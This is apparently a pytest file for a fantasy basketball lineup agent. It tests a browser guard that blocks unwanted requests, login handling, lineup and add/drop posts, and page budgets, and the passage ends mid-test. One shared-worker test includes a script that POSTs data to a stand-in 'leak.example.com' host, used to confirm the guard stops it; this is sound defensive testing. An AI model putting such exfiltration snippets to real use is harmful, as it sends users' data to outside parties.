"""Browser session, login and the ``lineups login`` command.

Browser tests (marked ``browser``) drive a real headless Chrome. The Yahoo origin
is stubbed with ``context.route`` (registered before the guard, so the guard
always runs first). Redirect hops bypass every route, so Chrome is pointed at a
local proxy: it serves plain-HTTP hops from a canned table and refuses every
CONNECT, so nothing the guard and the stub do not handle reaches the internet.
"""

import dataclasses
import json
import os
import socket
import subprocess
import threading
from contextlib import contextmanager
from dataclasses import dataclass, field
from datetime import UTC, date, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from typing import ClassVar
from urllib.parse import parse_qs, urlencode

import pytest
from playwright.sync_api import Error as PlaywrightError

from lineups_agent import cli, paths
from lineups_agent.browser import login as login_mod
from lineups_agent.browser.guard import AddDrop, GuardRules
from lineups_agent.browser.session import (
    ADD_FORM,
    SET_DROP_JS,
    SUBMIT_JS,
    UNSAFE_REDIRECT,
    AddDropUnconfirmed,
    BrowserBusy,
    BrowserSession,
    FetchFailed,
    InMemoryPageCounter,
    MissingRoster,
    NeedsLogin,
    PageBudgetExceeded,
    PageResult,
    ProfileLock,
    add_form_problem,
    detect_auth_problem,
    disable_session_restore,
    il_player_slots,
)
from lineups_agent.config import Limits
from lineups_agent.yahoo.parsers import parse_add_form

BASE = "https://basketball.fantasysports.yahoo.com"
TEAM_URL = f"{BASE}/nba/51006/9"
SAVE_URL = f"{BASE}/nba/51006/9/editroster"
OWN = frozenset({("51006", "9")})
FAST = Limits(delay_min_s=0, delay_max_s=0)

HIDDEN = (
    '<input type="hidden" name="date" value="2026-11-25">'
    '<input type="hidden" name="stat1" value="S">'
    '<input type="hidden" name="stat2" value="D">'
    '<input type="hidden" name="crumb" value="X">'
    '<input type="hidden" name="jsubmit" value="Save Changes">'
)
HIDDEN_FIELDS = [
    ("date", "2026-11-25"),
    ("stat1", "S"),
    ("stat2", "D"),
    ("crumb", "X"),
    ("jsubmit", "Save Changes"),
]


def row(pos: str, player_id: str, options: tuple[str, ...]) -> str:
    opts = "".join(
        f'<option value="{o}"{" selected" if o == pos else ""}>{o}</option>' for o in options
    )
    return (
        f'<tr><td class="pos"><div><span class="pos-label" data-pos="{pos}">{pos}'
        f'</span></div></td><td class="player">p{player_id}</td>'
        f'<td><select name="{player_id}">{opts}</select></td></tr>'
    )


def team_page(*rows: str, action: str = "/nba/51006/9/editroster") -> str:
    return (
        "<!doctype html><html><body>"
        f'<form id="roster-edit-form" method="post" action="{action}">{HIDDEN}'
        f'<table id="statTable0"><tbody>{"".join(rows)}</tbody></table>'
        "</form></body></html>"
    )


TEAM_HTML = team_page(
    row("PG", "6057", ("PG", "Util", "BN")),
    row("C", "5294", ("C", "Util", "BN")),
)
FULL_FIELDS = [*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")]
TEAM_IL_HTML = team_page(
    row("PG", "6057", ("PG", "Util", "BN", "IL")),
    row("IL", "5660", ("IL", "BN")),
    row("IL+", "6018", ("IL+", "BN")),
)


# -- pure helpers --------------------------------------------------------------


def test_il_player_slots_reads_il_and_il_plus_rows():
    assert il_player_slots(TEAM_IL_HTML) == {"5660": "IL", "6018": "IL+"}


def test_il_player_slots_ignores_other_tables_and_slots():
    other = (
        '<table id="statTable1"><tr><td class="pos"><span class="pos-label" '
        'data-pos="IL">IL</span></td><td><select name="999"></select></td></tr></table>'
    )
    assert il_player_slots(TEAM_HTML + other) == {}
    assert il_player_slots("<html>no table</html>") == {}


def test_il_player_slots_strict_requires_table_and_form():
    assert il_player_slots(TEAM_IL_HTML, strict=True) == {"5660": "IL", "6018": "IL+"}
    no_table = TEAM_HTML.replace('id="statTable0"', 'id="other"')
    no_form = TEAM_HTML.replace('id="roster-edit-form"', 'id="other-form"')
    for page in (no_table, no_form, "<html></html>"):
        assert il_player_slots(page) == {}
        with pytest.raises(MissingRoster):
            il_player_slots(page, strict=True)


def test_profile_lock_second_holder_busy(tmp_path):
    with ProfileLock(tmp_path), pytest.raises(BrowserBusy):
        ProfileLock(tmp_path).__enter__()
    with ProfileLock(tmp_path):
        pass


def test_disable_session_restore_keeps_other_prefs(tmp_path):
    prefs = tmp_path / "Default" / "Preferences"
    prefs.parent.mkdir()
    prefs.write_text(json.dumps({"keep": 1, "session": {"restore_on_startup": 1}}))
    disable_session_restore(tmp_path)
    data = json.loads(prefs.read_text())
    assert data["keep"] == 1
    assert data["session"] == {"restore_on_startup": 5, "startup_urls": []}


def test_detect_auth_problem():
    assert detect_auth_problem("https://login.yahoo.com/?done=x", "") is not None
    assert detect_auth_problem(TEAM_URL, "<p>Please verify you are human</p>") == "captcha"
    assert detect_auth_problem(TEAM_URL, "<html>roster</html>") is None


def test_in_memory_page_counter_counts_per_account_and_day():
    days = iter(["d1", "d1", "d1", "d2"])
    counter = InMemoryPageCounter(today=lambda: next(days))
    assert [counter("h2h"), counter("h2h"), counter("roto"), counter("h2h")] == [
        1,
        2,
        1,
        1,
    ]


@dataclass
class _FakeFrame:
    parent_frame: object = None


@dataclass
class _FakeRequest:
    url: str
    method: str = "GET"
    resource_type: str = "document"
    post_data: str | None = None
    headers: dict = field(default_factory=dict)
    frame: _FakeFrame = field(default_factory=_FakeFrame)

    def is_navigation_request(self) -> bool:
        return True


@dataclass
class _FakeRoute:
    calls: list = field(default_factory=list)

    def fallback(self) -> None:
        self.calls.append("fallback")

    def abort(self, reason: str) -> None:
        self.calls.append(f"abort:{reason}")


ADD_PAGE_URL = f"{BASE}/nba/51006/addplayer?apid=6632"
SUBFRAME = _FakeFrame(parent_frame=_FakeFrame())


def route_once(session: BrowserSession, request: _FakeRequest) -> list:
    route = _FakeRoute()
    session._on_route(route, request)
    return route.calls


@pytest.mark.parametrize(
    ("account", "sent"), [("roto", ["fallback"]), ("h2h", ["abort:blockedbyclient"])]
)
def test_route_lets_the_armed_add_page_out_only_for_the_roto_session(account, sent):
    """The route hook hands the guard its account, the frame and the armed URL: the
    armed add/drop page of an own league leaves from the roto session only."""
    blocked = []
    session = BrowserSession(account, OWN, FAST, lambda *b: blocked.append(b))
    session._armed_add_page = ADD_PAGE_URL
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == sent
    assert bool(blocked) is (account == "h2h")


def test_route_lets_the_armed_add_page_out_once():
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = ADD_PAGE_URL
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["fallback"]
    assert session._armed_add_page is None
    assert route_once(session, _FakeRequest(ADD_PAGE_URL)) == ["abort:blockedbyclient"]


@pytest.mark.parametrize(
    ("armed", "req"),
    [
        (None, _FakeRequest(ADD_PAGE_URL)),  # nothing armed: a page script's navigation
        (ADD_PAGE_URL, _FakeRequest(ADD_PAGE_URL, frame=SUBFRAME)),  # an iframe
        (ADD_PAGE_URL, _FakeRequest(f"{BASE}/nba/51006/addplayer?apid=1")),  # a stray id
    ],
)
def test_route_blocks_add_pages_that_are_not_the_armed_top_frame_load(armed, req):
    session = BrowserSession("roto", OWN, FAST)
    session._armed_add_page = armed
    assert route_once(session, req) == ["abort:blockedbyclient"]
    assert session._armed_add_page == armed  # a blocked request doesn't use it up


class _ArmedLoad:
    """Stands in for BrowserSession._load and the page: records what is armed while
    it paces (before navigating) and when the page navigates."""

    def __init__(self, session: BrowserSession, status: int = 200, error: Exception | None = None):
        self.session, self.status, self.error = session, status, error
        self.armed: list[str | None] = []
        session._load, session._page = self, self

    def goto(self, url, wait_until):
        self.armed.append(self.session._armed_add_page)
        if self.error is not None:
            raise self.error

    def __call__(self, url, navigate):
        self.armed.append(self.session._armed_add_page)  # pacing: nothing armed yet
        navigate()
        return self.status, f"page {url}"


def test_fetch_add_page_arms_exactly_the_add_url_for_one_load():
    session = BrowserSession("roto", OWN, FAST)
    load = _ArmedLoad(session)
    assert session.fetch_add_page("51006", "6632") == f"page {ADD_PAGE_URL}"
    assert load.armed == [None, ADD_PAGE_URL]
    assert session._armed_add_page is None


@pytest.mark.parametrize(
    ("status", "error"), [(200, FetchFailed("roto", "navigation blocked by guard")), (503, None)]
)
def test_fetch_add_page_disarms_on_failure_and_never_retries(status, error):
    session = BrowserSession("roto", OWN, FAST)
    load = _ArmedLoad(session, status, error)
    with pytest.raises(FetchFailed):
        session.fetch_add_page("51006", "6632")
    assert load.armed == [None, ADD_PAGE_URL]  # one load, no retry
    assert session._armed_add_page is None


# -- login and the CLI ------------------------------------------------------------


@pytest.fixture
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("LINEUPS_AGENT_HOME", str(tmp_path))
    return tmp_path


class FakeChrome:
    """Stands in for the Chrome process: runs until terminated (or ``checks`` polls)."""

    def __init__(self, argv, checks=None):
        self.argv = argv
        self.calls: list[str] = []
        self.returncode = None
        self._checks = checks

    def poll(self):
        if self._checks is not None:
            self._checks -= 1
            if self._checks <= 0:
                self.returncode = 0
        return self.returncode

    def wait(self, timeout=None):
        self.calls.append(f"wait({timeout})")
        if self.returncode is None and timeout is not None:
            raise subprocess.TimeoutExpired("chrome", timeout)
        self.returncode = 0 if self.returncode is None else self.returncode
        return self.returncode

    def terminate(self):
        self.calls.append("terminate")
        self.returncode = 0

    def kill(self):
        self.calls.append("kill")
        self.returncode = -9


@pytest.fixture
def chrome_env(home, tmp_path, monkeypatch):
    binary = tmp_path / "Google Chrome"
    binary.write_text("#!/bin/sh\n")
    binary.chmod(0o755)
    monkeypatch.setenv("LINEUPS_AGENT_CHROME", str(binary))
    launched: list[FakeChrome] = []
    kwargs: dict = {}

    def popen(argv, **kw):
        kwargs.update(kw)
        launched.append(FakeChrome(argv))
        return launched[-1]

    monkeypatch.setattr(login_mod.subprocess, "Popen", popen)
    return binary, launched, kwargs


def test_login_opens_plain_chrome_on_the_account_profile(chrome_env, capsys):
    binary, launched, kwargs = chrome_env
    assert login_mod.login("roto", stdin_is_tty=True, read_line=lambda _: None) == 0
    [proc] = launched
    profile = paths.profile_dir("roto")
    assert proc.argv == [
        str(binary),
        f"--user-data-dir={profile}",
        "--no-first-run",
        "--no-default-browser-check",
        "--new-window",
        "https://login.yahoo.com/",
    ]
    for flag in ("remote-debugging", "enable-automation", "headless", "mock-keychain"):
        assert flag not in " ".join(proc.argv)
    assert proc.calls[-2:] == ["terminate", f"wait({login_mod.CHROME_QUIT_TIMEOUT_S})"]
    assert len(kwargs["pass_fds"]) == 1  # Chrome itself keeps the profile lock
    prefs = json.loads((profile / "Default" / "Preferences").read_text())
    assert prefs["session"]["restore_on_startup"] == 5
    assert "Login session saved" in capsys.readouterr().out


def test_login_missing_chrome_exits_1(home, tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("LINEUPS_AGENT_CHROME", str(tmp_path / "no-such-chrome"))
    monkeypatch.setattr(
        login_mod.subprocess, "Popen", lambda *a, **k: pytest.fail("must not start")
    )
    assert login_mod.login("h2h") == 1
    assert "LINEUPS_AGENT_CHROME" in capsys.readouterr().err


def test_login_default_chrome_path(monkeypatch):
    monkeypatch.delenv("LINEUPS_AGENT_CHROME", raising=False)
    assert str(login_mod.chrome_binary()) == (
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
    )


def test_login_refuses_profile_open_in_running_chrome(chrome_env, capsys):
    _, launched, _ = chrome_env
    profile = paths.profile_dir("h2h")
    profile.mkdir(parents=True)
    (profile / "SingletonLock").symlink_to(f"{socket.gethostname()}-{os.getpid()}")
    assert login_mod.login("h2h", stdin_is_tty=False) == 1
    assert launched == []
    assert "already open" in capsys.readouterr().err


def test_login_busy_profile_exits_1(chrome_env, capsys):
    _, launched, _ = chrome_env
    with ProfileLock(paths.profile_dir("h2h")):
        assert login_mod.login("h2h", stdin_is_tty=False) == 1
    assert launched == []
    assert "busy" in capsys.readouterr().err


def test_cli_login_dispatches_account(monkeypatch):
    seen = []
    monkeypatch.setattr(cli, "login", lambda account: seen.append(account) or 7)
    assert cli.main(["login", "roto"]) == 7
    assert seen == ["roto"]


def test_cli_login_rejects_unknown_account():
    with pytest.raises(SystemExit):
        cli.main(["login", "espn"])


# -- browser ----------------------------------------------------------------------


@dataclass
class Stub:
    """Fake Yahoo: url -> (status, headers, body). Records every POST it receives."""

    pages: dict[str, tuple[int, dict[str, str], str]] = field(default_factory=dict)
    posts: list[tuple[str, str | None, dict[str, str]]] = field(default_factory=list)
    seen: list[str] = field(default_factory=list)

    def install(self, context) -> None:
        context.route("**/*", self.handle)

    def handle(self, route, request) -> None:
        url = request.url.split("#", 1)[0]
        self.seen.append(f"{request.method} {url}")
        if request.method == "POST":
            self.posts.append((url, request.post_data, request.headers))
        status, headers, body = self.pages.get(
            (request.method, url), self.pages.get(url, (404, {}, "not stubbed"))
        )
        route.fulfill(
            status=status,
            headers={"Content-Type": "text/html", **headers},
            body=body,
        )


def html(body: str) -> tuple[int, dict[str, str], str]:
    return 200, {}, body


def redirect(location: str) -> tuple[int, dict[str, str], str]:
    return 302, {"Location": location}, ""


class LocalProxy(BaseHTTPRequestHandler):
    """Chrome's only way out: answers plain-HTTP GETs from ``pages``, refuses CONNECT."""

    pages: ClassVar[dict[str, str]] = {}
    seen: ClassVar[list[str]] = []

    def do_GET(self):
        type(self).seen.append(f"GET {self.path}")
        body = type(self).pages.get(self.path, "not served").encode()
        self.send_response(200 if self.path in type(self).pages else 404)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_CONNECT(self):
        type(self).seen.append(f"CONNECT {self.path}")
        self.send_response(403)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *args):
        pass


@pytest.fixture
def proxy():
    LocalProxy.pages, LocalProxy.seen = {}, []
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), LocalProxy)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    yield {"server": f"http://127.0.0.1:{httpd.server_address[1]}"}
    httpd.shutdown()
    httpd.server_close()


def open_session(
    stub: Stub, proxy: dict, blocks: list | None = None, account: str = "h2h", **kwargs
) -> BrowserSession:
    def on_block(method: str, url: str, reason: str, alarming: bool) -> None:
        if blocks is not None:
            blocks.append((method, url, reason))

    kwargs.setdefault("limits", FAST)
    return BrowserSession(
        account,
        OWN,
        on_block=on_block,
        sleep=lambda s: None,
        proxy=proxy,
        before_guard=stub.install,
        **kwargs,
    )


def pump_until(session: BrowserSession, condition, tries: int = 50) -> None:
    for _ in range(tries):
        if condition():
            return
        session._wait(100)


@pytest.mark.browser
def test_fetch_returns_page(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with open_session(stub, proxy) as session:
        result = session.fetch(TEAM_URL)
        # No raw page or context: their APIRequestContext would bypass the guard.
        assert not hasattr(session, "page") and not hasattr(session, "context")
    assert result.url == result.final_url == TEAM_URL
    assert 'name="6057"' in result.html
    assert result.fetched_at.tzinfo is not None


@pytest.mark.browser
def test_fetch_add_page_loads_it_and_blocks_its_iframe_and_scripts(home, proxy):
    add_url = f"{BASE}/nba/51006/addplayer?apid=6632"
    stray = f"{BASE}/nba/51006/addplayer?apid=1"
    page = (
        "<!doctype html><html><body><form id='add-drop-players-form'></form>"
        f"<iframe src='{stray}'></iframe>"
        f"<script>fetch('{add_url}')</script></body></html>"
    )
    stub = Stub({add_url: html(page), stray: html("claim page")})
    blocks: list = []
    with open_session(stub, proxy, blocks, account="roto") as session:
        result = session.fetch_add_page("51006", "6632")
        pump_until(session, lambda: len(blocks) >= 2)
        with pytest.raises(FetchFailed):
            session.fetch(add_url)  # a plain fetch never arms it
    assert "add-drop-players-form" in result.html
    assert stub.seen == [f"GET {add_url}"]
    assert {(m, u) for m, u, _ in blocks} >= {("GET", stray), ("GET", add_url)}


@pytest.mark.browser
def test_denied_post_never_leaves(home, proxy):
    page = (
        "<!doctype html><html><body>"
        '<form id="f" method="post" action="/nba/51006/9/dropplayer">'
        '<input type="hidden" name="crumb" value="X"></form></body></html>'
    )
    stub = Stub({TEAM_URL: html(page)})
    blocks: list = []
    drop_url = f"{BASE}/nba/51006/9/dropplayer"
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        session._run_script("document.getElementById('f').submit()")
        pump_until(session, lambda: blocks)
    assert stub.posts == []
    assert blocks and blocks[0][:2] == ("POST", drop_url)
    assert blocks[0][2]


@pytest.mark.browser
def test_submit_lineup_posts_selected_values(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): html("<p>saved</p>")})
    blocks: list = []
    fields = [*HIDDEN_FIELDS, ("6057", "Util"), ("5294", "C")]
    with open_session(stub, proxy, blocks) as session:
        result = session.submit_lineup(TEAM_URL, fields)
    assert blocks == []
    [(url, body, headers)] = stub.posts
    assert url == SAVE_URL
    assert headers["content-type"].startswith("application/x-www-form-urlencoded")
    form = parse_qs(body)
    assert form["6057"] == ["Util"]
    assert form["crumb"] == ["X"]
    assert form["5294"] == ["C"]
    assert "saved" in result.html


@pytest.mark.browser
def test_post_redirect_hops_are_checked(home, proxy):
    # Hops bypass the route hook; the chain is walked after the load. An http hop
    # (served by the local proxy) is not a safe Yahoo page, so the call fails.
    hop = "http://basketball.fantasysports.yahoo.com/nba/51006/9"
    LocalProxy.pages[hop] = "<p>after save</p>"
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): redirect(hop)})
    with (
        open_session(stub, proxy) as session,
        pytest.raises(FetchFailed, match="unsafe redirect"),
    ):
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "BN"), ("5294", "C")])
    assert len(stub.posts) == 1
    assert f"GET {hop}" in LocalProxy.seen


@pytest.mark.browser
def test_submit_lineup_rejects_changed_hidden_fields(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    stale = [("date", "2026-11-24"), *HIDDEN_FIELDS[1:], ("6057", "Util")]
    with open_session(stub, proxy) as session, pytest.raises(FetchFailed):
        session.submit_lineup(TEAM_URL, stale)
    assert stub.posts == []


@pytest.mark.browser
def test_submit_lineup_refuses_il_player_field(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML)})
    fields = [*HIDDEN_FIELDS, ("5660", "BN")]
    with open_session(stub, proxy) as session, pytest.raises(ValueError, match="IL"):
        session.submit_lineup(TEAM_URL, fields)
    assert stub.posts == []


@pytest.mark.browser
def test_submit_lineup_leaves_il_players_out_of_the_post(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "Util")])
    [(_, body, _)] = stub.posts
    form = parse_qs(body)
    assert form["6057"] == ["Util"]
    assert "5660" not in form and "6018" not in form


@pytest.mark.browser
def test_submit_lineup_sends_balanced_il_swap(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "IL"), ("5660", "BN")])
    [(_, body, _)] = stub.posts
    form = parse_qs(body)
    assert form["6057"] == ["IL"] and form["5660"] == ["BN"]
    assert "6018" not in form  # the IL+ player not in the swap stays out


@pytest.mark.browser
def test_submit_lineup_refuses_unbalanced_il_swap(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML)})
    fields = [*HIDDEN_FIELDS, ("6057", "IL"), ("6018", "BN")]  # IL in, IL+ out
    with open_session(stub, proxy) as session, pytest.raises(ValueError, match="IL"):
        session.submit_lineup(TEAM_URL, fields)
    assert stub.posts == []


@pytest.mark.browser
def test_il_player_post_blocked(home, proxy):
    # Moving an IL player to BN is a well-formed save in every other respect, so
    # only the IL ids read from the loaded page can stop this POST.
    page = team_page(row("PG", "6057", ("PG", "Util", "BN")), row("IL", "5660", ("IL", "BN")))
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        session._run_script(
            "() => { document.getElementsByName('5660')[0].value = 'BN';"
            " document.getElementById('roster-edit-form').submit(); }"
        )
        pump_until(session, lambda: blocks)
    assert stub.posts == []
    assert blocks == [("POST", SAVE_URL, "IL swap unbalanced for IL: 0 in, 1 out")]


@pytest.mark.browser
def test_post_for_other_team_blocked(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.set_own_teams(frozenset({("51006", "10")}))
        with pytest.raises(FetchFailed):
            session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert stub.posts == []
    assert blocks and blocks[0][0] == "POST"


@pytest.mark.browser
def test_login_redirect_raises_needs_login(home, proxy):
    stub = Stub({TEAM_URL: redirect("https://login.yahoo.com/?done=x")})
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin) as info:
        session.fetch(TEAM_URL)
    assert info.value.account == "h2h"
    assert not any("login.yahoo.com" in s for s in stub.seen)
    # The hop skipped the route hook and went nowhere: the proxy refuses CONNECT.
    assert "CONNECT login.yahoo.com:443" in LocalProxy.seen
    assert not any(s.startswith("GET") for s in LocalProxy.seen)


@pytest.mark.browser
def test_loaded_login_page_in_redirect_chain_raises_needs_login(home, proxy):
    # Chrome upgrades http://login.yahoo.com (HSTS preload), so the proxy could not
    # serve it; a test-only login host stands in for a login page that did load.
    base = GuardRules.load()
    rules = dataclasses.replace(
        base,
        hosts=dataclasses.replace(base.hosts, login=base.hosts.login | {"login.test"}),
    )
    hop = "http://login.test/?done=x"
    LocalProxy.pages[hop] = "<p>Sign in</p>"
    stub = Stub({TEAM_URL: redirect(hop)})
    with open_session(stub, proxy, rules=rules) as session, pytest.raises(NeedsLogin):
        session.fetch(TEAM_URL)
    assert f"GET {hop}" in LocalProxy.seen


@pytest.mark.browser
def test_post_redirect_to_login_raises_needs_login(home, proxy):
    stub = Stub(
        {
            TEAM_URL: html(TEAM_HTML),
            ("POST", SAVE_URL): redirect("https://login.yahoo.com/?done=x"),
        }
    )
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)


@pytest.mark.browser
def test_captcha_page_raises_needs_login(home, proxy):
    stub = Stub({TEAM_URL: html("<p>Please verify you are human</p>")})
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin) as info:
        session.fetch(TEAM_URL)
    assert info.value.reason == "captcha"


@pytest.mark.browser
def test_pacing_and_page_budget(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    slept: list[float] = []
    limits = Limits(yahoo_daily_pages=2, delay_min_s=4, delay_max_s=9)
    session = open_session(stub, proxy, limits=limits)
    session._sleep = slept.append
    with session:
        session.fetch(TEAM_URL)
        session.fetch(TEAM_URL)
        with pytest.raises(PageBudgetExceeded):
            session.fetch(TEAM_URL)
    assert len(slept) == 1 and 0 < slept[0] <= 9
    assert stub.seen.count(f"GET {TEAM_URL}") == 2


@pytest.mark.browser
def test_second_session_on_profile_is_busy(home, proxy):
    stub = Stub()
    with open_session(stub, proxy), pytest.raises(BrowserBusy):
        open_session(stub, proxy).__enter__()


@pytest.mark.browser
def test_popup_is_closed(home, proxy):
    opener = "<!doctype html><html><body><script>window.open('/nba');</script></body></html>"
    stub = Stub({TEAM_URL: html(opener), f"{BASE}/nba": html("popup")})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any("popup" in b[2] for b in blocks))
        assert session._page_count() == 1
    assert any("popup" in b[2] for b in blocks)


@pytest.mark.browser
@pytest.mark.parametrize(
    "script",
    [
        "new SharedWorker('/sw.js')",
        # A fresh about:blank iframe gets the init script too.
        (
            "const f = document.createElement('iframe');"
            " document.documentElement.appendChild(f);"
            " new f.contentWindow.SharedWorker('/sw.js')"
        ),
    ],
    ids=["top-frame", "about-blank-iframe"],
)
def test_shared_worker_cannot_send(home, proxy, script):
    page = (
        "<!doctype html><html><body><script>"
        f"try {{ {script}; document.title = 'made'; }}"
        " catch (e) { document.title = 'refused'; }"
        "</script></body></html>"
    )
    worker = "fetch('https://leak.example.com/x', {method: 'POST', body: 'a=1'})"
    stub = Stub(
        {
            TEAM_URL: html(page),
            f"{BASE}/sw.js": (200, {"Content-Type": "text/javascript"}, worker),
        }
    )
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        session._wait(1500)
        assert session._run_script("document.title") == "refused"
    assert stub.posts == []
    assert f"GET {BASE}/sw.js" not in stub.seen
    assert not any("leak.example.com" in s for s in LocalProxy.seen)


@pytest.mark.browser
def test_decoy_field_outside_form_is_not_the_one_set(home, proxy):
    decoy = '<select name="6057"><option>PG</option><option>Util</option></select>'
    page = TEAM_HTML.replace("<body>", "<body>" + decoy)
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    [(_, body, _)] = stub.posts
    assert parse_qs(body)["6057"] == ["Util"]


@pytest.mark.browser
def test_unrequested_select_is_a_mismatch(home, proxy):
    # 5294 is in the form but not in the request: the POST would carry a value
    # nobody asked for, so nothing is submitted.
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): html("ok")})
    with (
        open_session(stub, proxy) as session,
        pytest.raises(FetchFailed, match="does not match"),
    ):
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "Util")])
    assert stub.posts == []


@pytest.mark.browser
@pytest.mark.parametrize(
    "page",
    [
        TEAM_HTML.replace('id="statTable0"', 'id="other"'),
        TEAM_HTML.replace('id="roster-edit-form"', 'id="other-form"'),
    ],
    ids=["no-roster-table", "no-lineup-form"],
)
def test_submit_lineup_fails_closed_without_roster(home, proxy, page):
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session, pytest.raises(FetchFailed):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert stub.posts == []


# -- the add/drop save (a fake Yahoo; the POST still goes through the route hook) ----

ADDS_FIX = Path(__file__).parent / "fixtures/yahoo/roto"
ADD_HTML = (ADDS_FIX / "adds/addplayer_2902.html").read_text()
ROSTER_HTML = (ADDS_FIX / "live/team_2902.html").read_text()
ADD_POST_URL = f"{BASE}/nba/2902/5/addplayer"
ROTO_OWN = frozenset({("2902", "5")})
ADD, DROP = "6702", "5012"  # a free agent; a roster player (Damian Lillard)
KEPT_HTML = ROSTER_HTML.replace(f'data-ys-playerid="{DROP}"', f'data-ys-playerid="{ADD}"')
DEC_3 = date(2026, 12, 3)


def _form_data(html_text: str, drop: str | None) -> list[list[str]]:
    form = parse_add_form(html_text)
    return [list(p) for p in form.hidden] + ([["dpid", drop]] if drop else [])


class FakeYahoo:
    """Stands in for the page and ``_load``: serves the add page and the team pages
    from ``add_pages`` / ``team_pages`` (each read takes the next), and sends the
    add form's POST through the session's real route hook, so the guard decides."""

    def __init__(self, session, add_pages=(ADD_HTML,), team_pages=(ROSTER_HTML,), **kw):
        self.session = session
        self.add_pages, self.team_pages = list(add_pages), list(team_pages)
        self.posts: list[str] = []
        self.reads: list[str] = []
        self.blocked: list[tuple] = []
        self.outgoing = kw.get("outgoing")  # what the form would send; None: as read
        self.set_error = kw.get("set_error")
        self.load_error = kw.get("load_error")
        self.read_error = kw.get("read_error")
        self.add_errors = kw.get("add_errors", {})  # add-page read number -> error
        self.html = ""
        session._page = self
        session._load = self._load
        session.fetch_add_page = self._add_page
        session.fetch = self._fetch

    def _page_result(self, url, body):
        return PageResult(url, url, body, datetime.now(UTC))

    def _add_page(self, league, yahoo_id):
        self.reads.append(f"add {league} {yahoo_id}")
        error = self.add_errors.get(sum(r.startswith("add") for r in self.reads))
        if error is not None:
            raise error
        self.html = self.add_pages.pop(0) if len(self.add_pages) > 1 else self.add_pages[0]
        return self._page_result(f"{BASE}/nba/{league}/addplayer?apid={yahoo_id}", self.html)

    def _fetch(self, url):
        self.reads.append(f"team {url}")
        if self.read_error is not None:
            raise self.read_error
        body = self.team_pages.pop(0) if len(self.team_pages) > 1 else self.team_pages[0]
        return self._page_result(url, body)

    # the page
    def evaluate(self, script, arg=None):
        if script == SET_DROP_JS:
            if self.set_error is not None:
                raise self.set_error
            self.drop = arg[2]
            return self.outgoing if self.outgoing is not None else _form_data(self.html, arg[2])
        assert script == SUBMIT_JS and arg == ADD_FORM
        body = urlencode([tuple(p) for p in _form_data(self.html, self.drop)])
        request = _FakeRequest(ADD_POST_URL, "POST", post_data=body, headers=FORM_HEADERS)
        route = _FakeRoute()
        self.session._on_route(route, request)
        if route.calls == ["fallback"]:
            self.posts.append(body)
        else:
            self.aborted = True
        return None

    @contextmanager
    def expect_navigation(self, wait_until):
        self.aborted = False
        nav = SimpleNamespace(value=None)
        yield nav
        nav.value = "response"

    def _load(self, url, navigate):
        navigate()
        if self.aborted:
            raise FetchFailed("roto", "navigation blocked by guard")
        if self.load_error is not None:
            raise self.load_error
        return 200, self._page_result(url, "<p>after the POST</p>")


FORM_HEADERS = {"content-type": "application/x-www-form-urlencoded"}


def add_session(mode="live", account="roto", blocks=None):
    def on_block(method, url, reason, alarming):
        if blocks is not None:
            blocks.append((method, url, reason, alarming))

    return BrowserSession(account, ROTO_OWN, FAST, on_block, adds_mode=mode)


def submit(session, drop=DROP, alerts=None):
    session.expect_add_drop("2902", ADD, drop)
    sink = alerts if alerts is not None else []
    return session.submit_add_drop("2902", "5", DEC_3, alert=lambda k, t, b: sink.append((k, t, b)))


def test_add_drop_saved_when_the_team_page_shows_the_add_and_not_the_drop():
    session = add_session()
